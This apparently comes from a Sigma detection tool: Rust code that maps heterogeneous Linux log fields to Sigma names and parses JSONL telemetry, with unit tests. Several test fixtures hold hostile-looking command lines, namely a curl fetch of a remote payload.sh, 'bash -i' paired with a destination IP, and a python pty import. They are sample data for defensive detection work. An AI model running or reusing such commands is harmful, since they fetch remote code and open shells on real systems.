//! Telemetry normalization mapping heterogeneous Linux logs to Sigma taxonomy.

use crate::error::SigCiError;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs::File;
use std::io::{BufRead, BufReader};
use std::path::Path;

/// Canonical telemetry event normalized to standard Sigma Linux field names.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct NormalizedEvent {
    #[serde(default)]
    pub id: String,
    #[serde(default)]
    pub category: String,
    #[serde(default)]
    pub expected_rule: Option<String>,
    #[serde(flatten)]
    pub fields: HashMap<String, serde_json::Value>,
}

impl NormalizedEvent {
    /// Retrieves a string representation of a field by exact, case-insensitive, or canonical Linux alias lookup.
    pub fn get_field(&self, key: &str) -> Option<String> {
        self.get_field_values(key).into_iter().next()
    }

    /// Retrieves all string values for a field (supporting both scalar JSON primitives and JSON arrays)
    /// across exact keys, case-insensitive keys, and canonical Linux telemetry aliases.
    pub fn get_field_values(&self, key: &str) -> Vec<String> {
        if let Some(val) = self.lookup_raw_value(key) {
            return extract_strings(val);
        }

        for alias in linux_field_aliases(key) {
            if let Some(val) = self.lookup_raw_value(alias) {
                return extract_strings(val);
            }
        }

        Vec::new()
    }

    /// Returns the normalized Sigma logsource category if present on the event.
    pub fn effective_category(&self) -> Option<&str> {
        if !self.category.is_empty() {
            return Some(self.category.as_str());
        }
        self.fields
            .get("logsource_category")
            .or_else(|| self.fields.get("event_category"))
            .and_then(|v| v.as_str())
    }

    fn lookup_raw_value(&self, key: &str) -> Option<&serde_json::Value> {
        if let Some(val) = self.fields.get(key) {
            return Some(val);
        }

        let key_lower = key.to_ascii_lowercase();
        self.fields
            .iter()
            .find(|(k, _)| k.to_ascii_lowercase() == key_lower)
            .map(|(_, v)| v)
    }
}

/// Maps standard Sigma Linux field names to common `auditd`, `syslog`, and eBPF telemetry field aliases.
fn linux_field_aliases(sigma_field: &str) -> &'static [&'static str] {
    match sigma_field.to_ascii_lowercase().as_str() {
        "image" => &["exe", "comm", "process_path", "binary", "program"],
        "commandline" => &["cmdline", "proctitle", "command", "args", "argv"],
        "parentimage" => &["parent_exe", "ppid_exe", "pcomm", "parent_process_path"],
        "parentcommandline" => &["parent_cmdline", "parent_command", "ppid_cmdline"],
        "user" => &["username", "uid", "auid", "euid", "account", "subj_user"],
        "currentdirectory" => &["cwd", "pwd", "working_directory"],
        "targetfilename" => &[
            "file_path",
            "path",
            "target_file",
            "filename",
            "name",
            "obj_path",
        ],
        "destinationip" => &["dst_ip", "dest_ip", "daddr", "remote_ip", "remote_addr"],
        "sourceip" => &["src_ip", "saddr", "local_ip", "client_ip"],
        "destinationport" => &["dst_port", "dest_port", "dport", "remote_port"],
        "sourceport" => &["src_port", "sport", "local_port"],
        "destinationhostname" => &["dst_host", "dest_host", "remote_host", "hostname", "query"],
        "containername" => &[
            "container_name",
            "k8s_container",
            "docker_name",
            "pod_container",
        ],
        "containerid" => &["container_id", "cid", "docker_id"],
        _ => &[],
    }
}

fn value_to_string(val: &serde_json::Value) -> Option<String> {
    match val {
        serde_json::Value::String(s) => Some(s.clone()),
        serde_json::Value::Number(n) => Some(n.to_string()),
        serde_json::Value::Bool(b) => Some(b.to_string()),
        _ => None,
    }
}

fn extract_strings(val: &serde_json::Value) -> Vec<String> {
    match val {
        serde_json::Value::Array(items) => items.iter().filter_map(value_to_string).collect(),
        other => value_to_string(other).into_iter().collect(),
    }
}

/// Parses a JSONL string into a vector of [`NormalizedEvent`] items with 1-based line numbers on error.
pub fn parse_jsonl_str(content: &str) -> Result<Vec<NormalizedEvent>, SigCiError> {
    let mut events = Vec::new();
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let event: NormalizedEvent =
            serde_json::from_str(trimmed).map_err(|err| SigCiError::TelemetryParse {
                line: line_num,
                reason: err.to_string(),
            })?;
        events.push(event);
    }
    Ok(events)
}

/// Streams and parses a JSONL telemetry file from disk into [`NormalizedEvent`] records.
pub fn load_events_from_jsonl(path: &Path) -> Result<Vec<NormalizedEvent>, SigCiError> {
    let file = File::open(path).map_err(|source| SigCiError::Io {
        path: path.to_path_buf(),
        source,
    })?;
    let reader = BufReader::new(file);
    let mut events = Vec::new();

    for (idx, line_res) in reader.lines().enumerate() {
        let line_num = idx + 1;
        let raw_line = line_res.map_err(|source| SigCiError::Io {
            path: path.to_path_buf(),
            source,
        })?;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let event: NormalizedEvent =
            serde_json::from_str(trimmed).map_err(|err| SigCiError::TelemetryParse {
                line: line_num,
                reason: err.to_string(),
            })?;
        events.push(event);
    }

    Ok(events)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_exact_and_case_insensitive_field_lookup() {
        let json = r#"{"id":"evt-1","category":"process_creation","Image":"/usr/bin/curl","commandline":"curl -s http://10.0.0.1/payload.sh"}"#;
        let events = parse_jsonl_str(json).expect("valid JSONL");
        assert_eq!(events.len(), 1);
        let evt = &events[0];
        assert_eq!(evt.get_field("Image").as_deref(), Some("/usr/bin/curl"));
        assert_eq!(evt.get_field("image").as_deref(), Some("/usr/bin/curl"));
        assert_eq!(
            evt.get_field("CommandLine").as_deref(),
            Some("curl -s http://10.0.0.1/payload.sh")
        );
    }

    #[test]
    fn test_linux_alias_normalization() {
        let json = r#"{"id":"evt-2","category":"process_creation","exe":"/bin/bash","proctitle":"bash -i","uid":0,"daddr":"198.51.100.42"}"#;
        let events = parse_jsonl_str(json).expect("valid JSONL");
        let evt = &events[0];
        assert_eq!(evt.get_field("Image").as_deref(), Some("/bin/bash"));
        assert_eq!(evt.get_field("CommandLine").as_deref(), Some("bash -i"));
        assert_eq!(evt.get_field("User").as_deref(), Some("0"));
        assert_eq!(
            evt.get_field("DestinationIp").as_deref(),
            Some("198.51.100.42")
        );
    }

    #[test]
    fn test_array_field_values() {
        let json = r#"{"id":"evt-3","CommandLine":["/usr/bin/python3","-c","import pty"]}"#;
        let events = parse_jsonl_str(json).expect("valid JSONL");
        let vals = events[0].get_field_values("CommandLine");
        assert_eq!(vals, vec!["/usr/bin/python3", "-c", "import pty"]);
    }

    #[test]
    fn test_malformed_jsonl_reports_line_number() {
        let jsonl = "{\"id\":\"ok\"}\n{\"id\":broken_json}";
        let err = parse_jsonl_str(jsonl).expect_err("should fail on line 2");
        match err {
            SigCiError::TelemetryParse { line, .. } => assert_eq!(line, 2),
            other => panic!("unexpected error variant: {other:?}"),
        }
    }
}
